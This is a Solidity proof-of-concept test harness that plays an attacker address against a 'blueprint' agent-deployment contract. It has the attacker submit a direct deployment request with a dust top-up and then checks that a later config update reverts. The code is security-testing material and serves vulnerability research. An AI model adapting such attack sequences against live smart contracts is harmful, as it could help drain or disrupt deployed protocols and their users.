// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L10_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant WORKER = address(0xCAFE);
    address constant LEGIT = address(0x1234);

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _fund(address who) private {
        mockToken.mint(who, 1000e18);
        vm.prank(who);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _legitBaseline() private returns (bytes32 pid, bytes32 req) {
        pid = keccak256("legit-project");
        vm.prank(LEGIT);
        req = blueprint.createAgentWithToken(pid, "prop", address(0), "url", address(mockToken));
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function _attackerRequest() private returns (bytes32 pid, bytes32 req) {
        pid = keccak256("attacker-project");
        vm.prank(ATTACKER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "prop", "url");
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req);
        // dust top-up (hypothesis step)
        vm.prank(ATTACKER);
        blueprint.userTopUp(address(mockToken), 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayments();
        _attacker(ATTACKER);
        _victim(LEGIT);
        _protocol(address(blueprint));

        _fund(LEGIT);
        _fund(ATTACKER);

        (bytes32 pidL, bytes32 reqL) = _legitBaseline();
        vm.prank(LEGIT);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector,
                address(mockToken), pidL, reqL, "cfg-before"
            )
        );
        assertTrue(okBefore, "baseline update should succeed");

        (bytes32 pidA, bytes32 reqA) = _attackerRequest();

        vm.prank(ATTACKER);
        bool okAfter = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector,
                address(mockToken), pidA, reqA, "cfg-after"
            )
        );
        assertFalse(okAfter, "update should revert for direct deployment request");
    }
}
